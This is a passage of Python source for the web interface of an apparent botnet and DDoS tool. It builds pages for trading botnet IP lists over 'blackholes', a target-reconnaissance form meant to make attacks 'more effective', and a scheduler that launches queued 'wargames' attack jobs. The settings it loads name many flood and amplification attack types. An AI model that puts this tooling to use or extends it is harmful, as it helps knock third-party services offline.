            params="link_source2="+escape(link_source2)+"&link_enckey="+escape(link_enckey)+"&link_topic="+escape(link_topic)+"&link_url="+escape(link_url)
            runCommandX("cmd_transfer_link",params)
            setTimeout("location.reload()", 10000)
            }
          }
        }
      }
</script>
</head><body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" onload="start()" onresize="resize()" onorientationchange="resize()" onmousedown="context.fillStyle='rgba(0,0,0,'+opacity+')'" onmouseup="context.fillStyle='rgb(0,0,0)'">
<canvas id="starfield" style="z-index:-1; background-color:#000000; position:fixed; top:0; left:0;"></canvas>
<br>
<center>
<table bgcolor="black" cellpadding="24" cellspacing="25" border="0"><tr>
  <td><a href="javascript:alert('Armada KATRAAZKA says: SSSSssshshhhh! """ + self.ranking + """,... this is our ship-library. You can take and leave links, without any price.');"><img src='data:image/png;base64,"""+self.alien10_img+"""'></a></td>
  <td>DATA/LINKS device: <font color='green'>ON</font><br><br><button title="Review stats from other motherships and share yours with them..." onclick="Grid()">VISIT GRID!</button> <button title="Visit ranking stats..." onclick="Ranking()">VISIT RANKING!</button> <br><br> <button title="Visit board panel..." onclick="Board()">VISIT BOARD!</button> <button title="Visit ship stats..." onclick="Stats()">VISIT STATS!</button> <button title="Visit global.streams..." onclick="Streams()">VISIT STREAMS!</button></td>
</tr></table>
<hr><br>
<center><table cellpadding="5" border="1"><tr><td>Blackhole/IP:</td><td><input type='text' name='link_source' id='link_source' size='20' value='"""+default_blackhole+"""'></td><td><button title="Download 'links' proposed by other motherships..." onclick="SyncLinks()">DOWNLOAD!</button></td><td><form method='GET'><input type="hidden" name="link_deckey" id="link_deckey" size="20" value='"""+self.crypto_key+"""' READONLY><a style='color:red;text-decoration:underline red;' onclick=javascript:Decrypt_links();>Try decryption!</a></td></tr></table></center></form><br><hr><form method='GET'><table cellpadding='5' cellspacing='5'><tr><td>TOPIC:</td><td> <select id="link_topic">
  <option value="OFF" selected>OFF - NO-Topic</option>
  <option value="WKP">WKP - Wikipedia + Knowledge</option>
  <option value="NSA">NSA - National Space/Security Agency</option>
  <option value="DPW">DPW - Deep Web / Dark Web</option>
  <option value="HCP">HCP - Hacking / Cracking / Phreaking</option>
  <option value="HAR">HAR - Hardware / Electronics</option>
  <option value="FPR">FPR - Freedom / Privacy / Rights</option>
  <option value="HAR">SEC - Hardering / C.R.Y.P.T.O</option>
  <option value="APT">APT - ArT.Trolling / #PSY-OPS</option>
  <option value="SPM">SPM - Propaganda + SPAM</option>
  <option value="SCI">SCI - SCience + phi</option>
  <option value="UFO">UFO - UFONET</option>
  </select></td></tr><tr><td>Your link:</td><td><input type="text" name="link_url" id="link_url" size="90" placeholder="http(s)://" required pattern="https?://.+"></td>
</tr><tr><td>Blackhole/IP:</td><td><input type='text' name='link_source2' id='link_source2' size='20' value='"""+default_blackhole+"""'></td></tr><tr><td><input type="hidden" name="link_enckey" id="link_enckey" size="20" value='"""+self.crypto_key+"""' READONLY></td></tr></table></form><button title="Send your link to other motherships..." onClick=Send() style="color:yellow; height:40px; width:240px; font-weight:bold; background-color:red; border: 2px solid yellow;">SEND!</button></pre></td></tr></table><br><br>
<hr><br>
<u>DATA.LINKS</u>: (Last Update: <font color='green'>"""+str(l)+"""</font>)<br><br>"""+links_table+"""<div id='cmdOut'></div><br><br>"""+ self.pages["/footer"]

    def html_streams(self):
        l = time.ctime(os.path.getmtime(self.streams_file)) # get last modified time
        now = strftime("%d-%m-%Y %H:%M:%S", gmtime())
        streams_table = self.generate_streams()
        return self.pages["/header"] + """<script language="javascript">
function Decrypt_streams(){
        stream_deckey=document.getElementById("stream_deckey").value
        if(stream_deckey == "") {
          window.alert("You need to enter a valid key (provided by someone)");
          return
         }else{
          params="stream_deckey="+escape(stream_deckey)
         runCommandX("cmd_decrypt_streams",params)
         panel_enc = document.getElementById("streams_panel_enc").style.display
         if(panel_enc == "block"){
           panel_enc = document.getElementById("streams_panel_enc").style.display = 'none';
        }
       }
      }
function Ranking() {
        var win_ranking = window.open("ranking","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Grid() {
        var win_grid = window.open("grid","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Board() {
        var win_board = window.open("board","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Stats() {
        var win_stats = window.open("stats","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Links() {
        var win_links = window.open("links","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function SyncStreams(){
        stream_source=document.getElementById("stream_source").value
        if(stream_source == "") {
          window.alert("You need to enter a valid IP (with a 'blackhole' listening on).");
          return
         }else{
          params="stream_source="+escape(stream_source)
         runCommandX("cmd_sync_streams",params)
         setTimeout("location.reload()", 10000)
         }
      }
function StreamFilter(filter, key) {
        params="filter="+escape(filter)+"&key="+escape(key)
        runCommandX("cmd_stream_filter", params)
        setTimeout("Decrypt_streams()", 2000)
}
function Send() {
        stream_source2=document.getElementById("stream_source2").value
        stream_enckey=document.getElementById("stream_enckey").value
        stream_topic=document.getElementById("stream_topic").value
        stream_url=document.getElementById("stream_url").value
        if(stream_source2 == "") {
          window.alert("You need to enter a valid IP (with a 'blackhole' listening on).");
          return
        }else{
          if(stream_enckey == "") {
            window.alert("You need to enter a valid key (provided by someone)");
            return
          }else{
            if (stream_url.startsWith("https://www.youtube.com/watch?v=") == false){
            window.alert("You need to enter a valid (only Youtube is supported) URL stream (ex: https://www.youtube.com/watch?v=xxxxxxxxxxx)");
            return
          }else{
            params="stream_source2="+escape(stream_source2)+"&stream_enckey="+escape(stream_enckey)+"&stream_topic="+escape(stream_topic)+"&stream_url="+escape(stream_url)
            runCommandX("cmd_transfer_stream",params)
            setTimeout("location.reload()", 10000)
            }
          }
        }
      }

function PlayStream(stream_num) {
                var str1 = "play_button_";
                var str2 = stream_num;
                var play_button_id = str1.concat(str2);
                var str3 = "video_";
                var video_play = str3.concat(str2);
                video_id = document.getElementById(play_button_id).value;
                document.getElementById(play_button_id).style.display = 'none';
                document.getElementById(video_play).style.display = 'block';
                document.getElementById(video_play).innerHTML = "<div id='player'></div>";
                var tag = document.createElement('script');
                tag.src = "https://www.youtube.com/iframe_api";
                var firstScriptTag = document.getElementsByTagName('script')[0];
                firstScriptTag.parentNode.insertBefore(tag, firstScriptTag);
            }
            var player;
            function onYouTubeIframeAPIReady() {
                player = new YT.Player('player', {
                    height: '390',
                    width: '640',
                    videoId: video_id,
                    events: {
                        'onReady': onPlayerReady,
                        'onStateChange': onPlayerStateChange
                    }
                });
            }
            function onPlayerReady(event) {
                event.target.playVideo();
            }
            var done = false;
            function onPlayerStateChange(event) {
                if (event.data == YT.PlayerState.PLAYING && !done) {
                    done = true;
                }
                if (event.data === 0) {
                   document.getElementById(play_button_id).style.display = 'block';
                   document.getElementById(video_play).style.display = 'none';
                  }
            }
            function stopVideo() {
                player.stopVideo();
                   document.getElementById(play_button_id).style.display = 'block';
                   document.getElementById(video_play).style.display = 'none';
            }
</script>
</head><body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" onload="start()" onresize="resize()" onorientationchange="resize()" onmousedown="context.fillStyle='rgba(0,0,0,'+opacity+')'" onmouseup="context.fillStyle='rgb(0,0,0)'">
<canvas id="starfield" style="z-index:-1; background-color:#000000; position:fixed; top:0; left:0;"></canvas>
<br>
<center>
<table bgcolor="black" cellpadding="24" cellspacing="25" border="0"><tr>
  <td><a href="javascript:alert('Dr. UHÑÄAUFKATRAAZKA says: Hello! """ + self.ranking + """,... these are the current (audio/video/live) streams available. Enjoy!');"><img src='data:image/png;base64,"""+self.alien9_img+"""'></a></td>
  <td>STREAMS device: <font color='green'>ON</font><br><br><button title="Review stats from other motherships and share yours with them..." onclick="Grid()">VISIT GRID!</button> <button title="Visit ranking stats..." onclick="Ranking()">VISIT RANKING!</button> <br><br> <button title="Visit board panel..." onclick="Board()">VISIT BOARD!</button> <button title="Visit ship stats..." onclick="Stats()">VISIT STATS!</button> <button title="Visit ship.links..." onclick="Links()">VISIT LINKS!</button></td>
</tr></table>
<hr><br>
<center><table cellpadding="5" border="1"><tr><td>Blackhole/IP:</td><td><input type='text' name='stream_source' id='stream_source' size='20' value='"""+default_blackhole+"""'></td><td><button title="Download 'streams' proposed by other motherships..." onclick="SyncStreams()">DOWNLOAD!</button></td><td><form method='GET'><input type="hidden" name="stream_deckey" id="stream_deckey" size="20" value='"""+self.crypto_key+"""' READONLY><a style='color:red;text-decoration:underline red;' onclick=javascript:Decrypt_streams();>Try decryption!</a></td></tr></table></center></form><br><hr><form method='GET'><table cellpadding='5' cellspacing='5'><tr><td>TOPIC:</td><td> <select id="stream_topic">
  <option value="OFF" selected>OFF - NO-Topic</option>
  <option value="WKP">WKP - Wikipedia + Knowledge</option>
  <option value="NSA">NSA - National Space/Security Agency</option>
  <option value="DPW">DPW - Deep Web / Dark Web</option>
  <option value="HCP">HCP - Hacking / Cracking / Phreaking</option>
  <option value="HAR">HAR - Hardware / Electronics</option>
  <option value="FPR">FPR - Freedom / Privacy / Rights</option>
  <option value="HAR">SEC - Hardering / C.R.Y.P.T.O</option>
  <option value="APT">APT - ArT.Trolling / #PSY-OPS</option>
  <option value="SPM">SPM - Propaganda + SPAM</option>
  <option value="SCI">SCI - SCience + phi</option>
  <option value="UFO">UFO - UFONET</option>
  </select></td></tr><tr><td>Your (url) stream:</td><td><input type="text" name="stream_url" id="stream_url" size="90" placeholder="http(s)://" required pattern="https?://.+"></td>
</tr><tr><td>Blackhole/IP:</td><td><input type='text' name='stream_source2' id='stream_source2' size='20' value='"""+default_blackhole+"""'></td></tr><tr><td><input type="hidden" name="stream_enckey" id="stream_enckey" size="20" value='"""+self.crypto_key+"""' READONLY></td></tr></table></form><button title="Send your stream to other motherships..." onClick=Send() style="color:yellow; height:40px; width:240px; font-weight:bold; background-color:red; border: 2px solid yellow;">SEND!</button></pre></td></tr></table><br><br>
<hr><br>
<u>VIDEO.STREAMS</u>: (Last Update: <font color='green'>"""+str(l)+"""</font>)<br><br>"""+streams_table+"""<div id='cmdOut'></div><br><br>"""+ self.pages["/footer"]

    def html_games(self):
        games_table = self.generate_games()
        return self.pages["/header"] + """<script language="javascript">
function Ranking() {
        var win_ranking = window.open("ranking","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Wargames() {
        var win_wargames = window.open("wargames","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Grid() {
        var win_grid = window.open("grid","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Board() {
        var win_board = window.open("board","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Stats() {
        var win_stats = window.open("stats","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function PlayGame() {
        var win_game = window.open("spaceinvaders","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
            }
</script>
</head><body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" onload="start()" onresize="resize()" onorientationchange="resize()" onmousedown="context.fillStyle='rgba(0,0,0,'+opacity+')'" onmouseup="context.fillStyle='rgb(0,0,0)'">
<canvas id="starfield" style="z-index:-1; background-color:#000000; position:fixed; top:0; left:0;"></canvas>
<br>
<center>
<table bgcolor="black" cellpadding="24" cellspacing="25" border="0"><tr>
  <td><a href="javascript:alert('Barrier UJJJHGYTYGASOO-IV says: HI slave!... I mean ... worker!... I mean, """ + self.ranking + """,... Do you wanna play some games?!');"><img src='data:image/png;base64,"""+self.alien12_img+"""'></a></td>
  <td>GAMES device: <font color='green'>ON</font><br><br><button title="Review stats from other motherships and share yours with them..." onclick="Grid()">VISIT GRID!</button> <button title="Visit ranking stats..." onclick="Ranking()">VISIT RANKING!</button> <br><br> <button title="Visit board panel..." onclick="Board()">VISIT BOARD!</button> <button title="Visit ship stats..." onclick="Stats()">VISIT STATS!</button> <button title="Visit current ship.Wargames..." onclick="Wargames()">VISIT WARGAMES!</button></td>
</tr></table>
<hr><br>
<u>SHIP.GAMES</u>: <br><br>"""+games_table+"""<br><br>"""+ self.pages["/footer"]

    def html_spaceinvaders(self):
        return self.pages["/header"] + """<script language="javascript"></script>
</head><body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" onload="start()" onresize="resize()" onorientationchange="resize()" onmousedown="context.fillStyle='rgba(0,0,0,'+opacity+')'" onmouseup="context.fillStyle='rgb(0,0,0)'">
<canvas id="starfield" style="z-index:-1; background-color:#000000; position:fixed; top:0; left:0;"></canvas>
<br><center>
<hr><br>
        <div id="gamecontainer">
        <canvas id="gameCanvas"></canvas>
        </div>
        <div id="info">
            <p>Move with arrow keys or swipe, fire with the space bar or touch. The invaders get faster and drop
                more bombs as you complete each level!</p>
        </div></script><script src="js/spaceinvaders.js"></script><script>
            var canvas = document.getElementById("gameCanvas");
            canvas.width = 800;
            canvas.height = 600;
            var game = new Game();
            game.initialise(canvas);
            game.start();
            window.addEventListener("keydown", function keydown(e) {
                var keycode = e.which || window.event.keycode;
                //  Supress further processing of left/right/space (37/29/32)
                if(keycode == 37 || keycode == 39 || keycode == 32) {
                    e.preventDefault();
                }
                game.keyDown(keycode);
            });
            window.addEventListener("keyup", function keydown(e) {
                var keycode = e.which || window.event.keycode;
                game.keyUp(keycode);
            });
            window.addEventListener("touchstart", function (e) {
                game.touchstart(e);
            }, false);
            window.addEventListener('touchend', function(e){
                game.touchend(e);
            }, false);
            window.addEventListener('touchmove', function(e){
                game.touchmove(e);
            }, false);
            function toggleMute() {
                game.mute();
                document.getElementById("muteLink").innerText = game.sounds.mute ? "unmute" : "mute";
            }
        </script><br><br>"""+ self.pages["/footer"]

    def html_browser(self):
        browser_table = self.generate_browser()
        return self.pages["/header"] + """<script language="javascript">
function Ranking() {
        var win_ranking = window.open("ranking","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Grid() {
        var win_grid = window.open("grid","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Board() {
        var win_board = window.open("board","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Links() {
        var win_links = window.open("links","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Streams() {
        var win_streams = window.open("streams","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
            }
</script>
</head><body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" onload="start()" onresize="resize()" onorientationchange="resize()" onmousedown="context.fillStyle='rgba(0,0,0,'+opacity+')'" onmouseup="context.fillStyle='rgb(0,0,0)'">
<canvas id="starfield" style="z-index:-1; background-color:#000000; position:fixed; top:0; left:0;"></canvas>
<br>
<center>
<table bgcolor="black" cellpadding="24" cellspacing="25" border="0"><tr>
  <td><a href="javascript:alert('Rockoide GRAAANJJÄEEEB says: HI organic living structure..., """ + self.ranking + """,... You can navigate/surf the Net from here...');"><img src='data:image/png;base64,"""+self.alien13_img+"""'></a></td>
  <td>BROWSER device: <font color='green'>ON</font><br><br><button title="Review stats from other motherships and share yours with them..." onclick="Grid()">VISIT GRID!</button> <button title="Visit ranking stats..." onclick="Ranking()">VISIT RANKING!</button> <br><br> <button title="Visit board panel..." onclick="Board()">VISIT BOARD!</button> <button title="Visit ship.Links..." onclick="Links()">VISIT LINKS!</button> <button title="Visit current ship.Streams..." onclick="Streams()">VISIT STREAMS!</button></td>
</tr></table>
<hr><br>"""+browser_table+"""<br><br>"""+ self.pages["/footer"]

    def html_globalnet(self):
        l = time.ctime(os.path.getmtime(self.links_file)) # get last modified time
        globalnet_table = self.generate_globalnet()
        return self.pages["/header"] + """<script language="javascript">
function Ranking() {
        var win_ranking = window.open("ranking","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Grid() {
        var win_grid = window.open("grid","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Board() {
        var win_board = window.open("board","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Warps() {
        var win_blackholes = window.open("blackholes","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function SyncGlobalnet(){
        globalnet_source=document.getElementById("globalnet_source").value
        if(globalnet_source == "") {
          window.alert("You need to enter a valid IP (with a 'blackhole' listening on).");
          return
         }else{
          params="globalnet_source="+escape(globalnet_source)
         runCommandX("cmd_sync_globalnet",params)
         setTimeout("location.reload()", 10000)
         }
      }
function Decrypt_globalnet(){
        globalnet_deckey=document.getElementById("globalnet_deckey").value
        if(globalnet_deckey == "") {
          window.alert("You need to enter a valid key (provided by someone)");
          return
         }else{
          params="globalnet_deckey="+escape(globalnet_deckey)
         runCommandX("cmd_decrypt_globalnet",params)
         panel_enc = document.getElementById("globalnet_panel_enc").style.display
         if(panel_enc == "block"){
           panel_enc = document.getElementById("globalnet_panel_enc").style.display = 'none';
        }
       }
      }
function GlobalnetFilter(filter, key) {
        params="filter="+escape(filter)+"&key="+escape(key)
        runCommandX("cmd_globalnet_filter", params)
        setTimeout("Decrypt_globalnet()", 2000)
}
function Send() {
        globalnet_source2=document.getElementById("globalnet_source2").value
        globalnet_enckey=document.getElementById("globalnet_enckey").value
        globalnet_owner=document.getElementById("globalnet_owner").value
        globalnet_comment=document.getElementById("globalnet_comment").value
        globalnet_warp=document.getElementById("globalnet_warp").value
        if(globalnet_source2 == "") {
          window.alert("You need to enter a valid IP (with a 'blackhole' listening on).");
          return
        }else{
          if(globalnet_enckey == "") {
            window.alert("You need to enter a valid key (provided by someone)");
            return
          }else{
            params="globalnet_source2="+escape(globalnet_source2)+"&globalnet_enckey="+escape(globalnet_enckey)+"&globalnet_owner="+escape(globalnet_owner)+"&globalnet_comment="+escape(globalnet_comment)+"&globalnet_warp="+escape(globalnet_warp)
            runCommandX("cmd_transfer_globalnet",params)
            setTimeout("location.reload()", 10000)
          }
        }
      }
</script>
</head><body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" onload="start()" onresize="resize()" onorientationchange="resize()" onmousedown="context.fillStyle='rgba(0,0,0,'+opacity+')'" onmouseup="context.fillStyle='rgb(0,0,0)'">
<canvas id="starfield" style="z-index:-1; background-color:#000000; position:fixed; top:0; left:0;"></canvas>
<br>
<center>
<table bgcolor="black" cellpadding="24" cellspacing="25" border="0"><tr>
  <td><a href="javascript:alert('Senator M.BIRDY says: Welcome ..., """ + self.ranking + """,... These are other visible motherships detected by our technology that are currently working for the Federation... You can contribute by uploading your location... Remember, to be a strong network always depends on you!');"><img src='data:image/png;base64,"""+self.alien11_img+"""'></a></td>
  <td>RADAR device: <font color='green'>ON</font><br><br><button title="Review stats from other motherships and share yours with them..." onclick="Grid()">VISIT GRID!</button> <button title="Visit ranking stats..." onclick="Ranking()">VISIT RANKING!</button> <br><br> <button title="Visit board panel..." onclick="Board()">VISIT BOARD!</button> <button title="Visit visible blackhole.Warps..." onclick="Warps()">VISIT WARPS!</button></td></tr></table>
<hr><br>
<center><table cellpadding="5" border="1"><tr><td>Blackhole/IP:</td><td><input type='text' name='globalnet_source' id='globalnet_source' size='20' value='"""+default_blackhole+"""'></td><td><button title="Download 'locations' proposed by other motherships..." onclick="SyncGlobalnet()">DOWNLOAD!</button></td><td><form method='GET'><input type="hidden" name="globalnet_deckey" id="globalnet_deckey" size="20" value='"""+self.crypto_key+"""' READONLY><a style='color:red;text-decoration:underline red;' onclick=javascript:Decrypt_globalnet();>Try decryption!</a></td></tr></table></center></form><br><hr><form method='GET'><table cellpadding='5' cellspacing='5'><tr>
<td>Owner (your nick):</td><td><input type="text" maxlength="12" pattern=".{3,12}" title="3 to 12 characters" name="globalnet_owner" id="globalnet_owner" size="12" placeholder="Anonymous"></td></tr><tr><td>Ship Description (short comment):</td><td><input type="text" maxlength="90" name="globalnet_comment" id="globalnet_comment" size="90" placeholder="Uplink open from 00:00-GMT3 until 02:00-GMT3"></td></tr><tr><td>WARPING:</td><td> <select id="globalnet_warp">
  <option value="OFF" selected>OFF - Blackhole technology is -OFF-</option>
  <option value="ON1">ON1 - Blackhole technology is -ON- (download only)</option>
  <option value="ON2">ON2 - Blachhole technology is -ON- (upload/download)</option>
  </select></td></tr><tr><td>Blackhole/IP:</td><td><input type='text' name='globalnet_source2' id='globalnet_source2' size='20' value='"""+default_blackhole+"""'></td></tr><tr><td><input type="hidden" name="globalnet_enckey" id="globalnet_enckey" size="20" value='"""+self.crypto_key+"""' READONLY></td></tr></table></form><button title="Send your location to other motherships..." onClick=Send() style="color:yellow; height:40px; width:240px; font-weight:bold; background-color:red; border: 2px solid yellow;">SUBMIT!</button></pre></td></tr></table><br><br><hr><br><u>GLOBAL.NET</u>: (Last Update: <font color='green'>"""+str(l)+"""</font>)<br><br>"""+globalnet_table+"""<div id='cmdOut'></div><br><br>"""+ self.pages["/footer"]

    def html_abduction(self):
        return self.pages["/header"] + """<script language="javascript"> 
function Requests() {
        var win_requests = window.open("requests","_blank","fullscreen=no, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Start(){
        target=document.getElementById("target").value
        String.prototype.startsWith = function(prefix){
        return this.indexOf(prefix) === 0;
        }
        if(target.startsWith("http")){
        params="target="+escape(target)
        }else{
          window.alert("Target url not valid! -> It should starts with 'http(s)://'");
          return
        }
        runCommandX("cmd_abduction",params)
}
</script></head>
<body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" onload="start()" onresize="resize()" onorientationchange="resize()" onmousedown="context.fillStyle='rgba(0,0,0,'+opacity+')'" onmouseup="context.fillStyle='rgb(0,0,0)'">
<canvas id="starfield" style="z-index:-1; background-color:#000000; position:fixed; top:0; left:0;"></canvas>
<br>
<center>
<table cellpadding="38" cellspacing="38">
<tr>
 <td>
 </td>
 <td>
        <table bgcolor="black" cellpadding="24" cellspacing="25" border="1">
        <tr>
<td>
<pre>
  This feature will provide you information about target's web server. 
  You can use this before to attack to be more effective.

  <button title="Configure how you will perform requests (proxy, HTTP headers, etc)..." onclick="Requests()">Configure requests</button>

<hr>
  Set your target: <input type="text" name="target" id="target" size="30" placeholder="http(s)://" required pattern="https?://.+">

<hr>
   <button title="Start to research about your target's webserver configuration..." onClick=Start() style="color:yellow; height:40px; width:240px; font-weight:bold; background-color:red; border: 2px solid yellow;">RESEARCH!</button> 
</pre>
</td></tr></table>
<br><br><hr><br>
<div id="cmdOut"></div><center>""" + self.pages["/footer"]

    def html_blackholes(self):
        return self.pages["/header"] + """<script language="javascript">
function Decrypt(){
        blackhole_key=document.getElementById("blackhole_key").value
        if(blackhole_key == "") {
          window.alert("You need to enter a valid key (provided by someone)");
          return
         }else{
          params="blackhole_key="+escape(blackhole_key)
         runCommandX("cmd_decrypt",params)
         document.getElementById("nb1").style.display = "none";
         }
      }
</script>
<script language="javascript">
function RefreshBlackhole(){
        blackholes_source=document.getElementById("blackholes_source").value
        if(blackholes_source == "") {
          window.alert("You need to enter a valid IP (with a 'blackhole' listening on).");
          return
         }else{
          params="blackholes_source="+escape(blackholes_source)
         runCommandX("cmd_refresh_blackholes",params)
         document.getElementById("nb1").style.display = "none";
         setTimeout("location.reload()", 10000)
         }
      }
</script>
<script language="javascript">
function Download_Botnet_IP(single_ip_num){
        var a = "down_ip_";
        var b = single_ip_num;
        var c = a.concat(b);
        blackhole=document.getElementById(c).value
        params="blackhole="+escape(blackhole)
        runCommandX("cmd_download_botnet_ip",params)      
        }
</script>
<script language="javascript">
function Upload_Botnet_IP(single_ip_num){
        var a = "up_ip_";
        var b = single_ip_num;
        var c = a.concat(b);
        blackhole=document.getElementById(c).value
        params="blackhole="+escape(blackhole)
        runCommandX("cmd_upload_botnet_ip",params)      
        }
</script>
</head><body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" onload="start()" onresize="resize()" onorientationchange="resize()" onmousedown="context.fillStyle='rgba(0,0,0,'+opacity+')'" onmouseup="context.fillStyle='rgb(0,0,0)'">
<canvas id="starfield" style="z-index:-1; background-color:#000000; position:fixed; top:0; left:0;"></canvas>
<br>
<center><table cellpadding="2" cellspacing="2"><tr><td><table cellpadding="5" cellspacing="5"><tr>
<td>Blackhole/IP:</td>
<td><input type="text" name="blackholes_source" id="blackholes_source" size="20" value='"""+default_blackhole+"""'></td> 
</tr></table></td><td><button title="Refreshing blackhole..." onClick="RefreshBlackhole()" style="color:yellow; height:40px; width:200px; font-weight:bold; background-color:red; border: 2px solid yellow;">Open Warp!</button></td></tr></table>
<hr>
<table cellpadding="5" cellspacing="5"><tr>
<td><a href="javascript:alert('Dhïkta says: """ + self.ranking + """... I can open warps directly to blackholes created by other motherships. This is nice to share and increase your legion on a crypto-distributed (P2P) way...');"><img src='data:image/png;base64,"""+self.alien3_img+"""'></a></td><td>
<table cellpading="5" cellspacing="10"><tr><td>
<form method='GET'>
Your key: <input type="text" name="blackhole_key" id="blackhole_key" size="20" value='"""+self.crypto_key+"""'>
</td></tr><tr><td>
<a style='color:red;text-decoration:underline red;' onclick=javascript:Decrypt();>Try decryption!</a>
</form>
</td></tr></table></td></tr></table>
<hr><br>
</center>
Last update: <font color='"""+ self.blackholes_status_color + """'>"""+ self.blackholes_datetime + """</font><br><br>
<div id="cmdOut"></div>
<div id="nb1" style="display: block;">"""+self.blackholes_text+"""</div>
""" + self.pages["/footer"]

    def wargames_engage_routine(self, wargames_engage_list): # check jobs when gui refresh (global army supply)
        sep = wargames_msg_sep
        flag_ufosyn = None
        flag_spray = None
        flag_smurf = None
        flag_xmas = None
        flag_nuke = None
        flag_tachyon = None
        flag_monlist = None
        flag_fraggle = None
        flag_sniper = None
        flag_ufoack = None
        flag_uforst = None
        flag_droper = None
        flag_overlap = None
        flag_pinger = None
        flag_ufoudp = None
        for job in wargames_engage_list:
            job_t2 = job.rsplit(sep, 1)[0]
            job_creation = job_t2.rsplit(sep, 1)[0]
            job_target = job_t2.rsplit(sep, 1)[1]
            job_estimated = job.rsplit(sep, 1)[1]
            self.decrypt(self.crypto_key, job_estimated)
            if self.decryptedtext:
                job_estimated_dec = self.decryptedtext
            else:
                job_estimated_dec = ""
            self.decryptedtext = ""
            now = strftime("%d-%m-%Y %H:%M:%S", gmtime())
            now = strptime(now, "%d-%m-%Y %H:%M:%S")
            try:
                job_estimated_dec = strptime(job_estimated_dec.decode('utf-8'), "%d-%m-%Y %H:%M:%S")
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                job_estimated_dec = strptime(job_estimated_dec, "%d-%m-%Y %H:%M:%S")
            if (job_estimated_dec == now or job_estimated_dec < now): # engage it! (when 'now' or '<')
                self.decrypt(self.crypto_key, job_target)
                if self.decryptedtext:
                    job_target_dec = self.decryptedtext
                else:
                    job_target_dec = ""
                self.decryptedtext = ""
                if job_target_dec != "":
                    job_target_dec = "http://" + job_target_dec # set target prefix to http://
                    if not safe_target(job_target_dec):
                        # C3: wargames.txt is community-supplied (grider port
                        # 9992 / a synced blackhole): an unvalidated value used
                        # to be interpolated into os.system() -> remote exec.
                        logging.getLogger("ufonet.webgui").warning(
                            "Refusing wargames job with an unsafe target: %r",
                            str(job_target_dec)[:80])
                        job_target_dec = ""
                    try: # read global army supply (json)
                        with open(self.mothership_supplycfg_file) as data_file:
                            data = json.load(data_file)
                    except (OSError, ValueError):
                        print('[Info] [AI] Cannot found: "core/json/supplycfg.json" -> [Generating!]')
                        with open(self.mothership_supplycfg_file, "w") as f:
                            json.dump({"botnet": 1, "loic": 0, "loris": 0, "ufosyn": 0, "spray": 0, "smurf": 0, "xmas": 0, "nuke": 0, "tachyon": 0, "monlist": 0, "fraggle": 0, "sniper": 0, "ufoack": 0, "uforst": 0, "droper": 0, "overlap": 0, "pinger": 0, "ufoudp": 0, "memcached": 0, "chargen": 0, "cldap": 0, "ssdp": 0, "qotd": 0, "tftp": 0, "wsdisco": 0, "coap": 0, "mssql": 0, "arms": 0, "plex": 0, "netbios": 0, "ripv1": 0, "middlebox": 0, "rapidreset": 0, "slowread": 0, "goldeneye": 0, "finflood": 0}, f, indent=4)
                    with open(self.mothership_supplycfg_file) as data_file:
                        data = json.load(data_file)
                    self.supply_botnet = data["botnet"]
                    self.supply_loic = data["loic"]
                    self.supply_loris = data["loris"]
                    self.supply_ufosyn = data["ufosyn"]
                    self.supply_spray = data["spray"]
                    self.supply_smurf = data["smurf"]
                    self.supply_xmas = data["xmas"]
                    self.supply_nuke = data["nuke"]
                    self.supply_tachyon = data["tachyon"]
                    self.supply_monlist = data["monlist"]
                    self.supply_fraggle = data["fraggle"]
                    self.supply_sniper = data["sniper"]
                    self.supply_ufoack = data["ufoack"]
                    self.supply_uforst = data["uforst"]
                    self.supply_droper = data["droper"]
                    self.supply_overlap = data["overlap"]
                    self.supply_pinger = data["pinger"]
                    self.supply_ufoudp = data["ufoudp"]
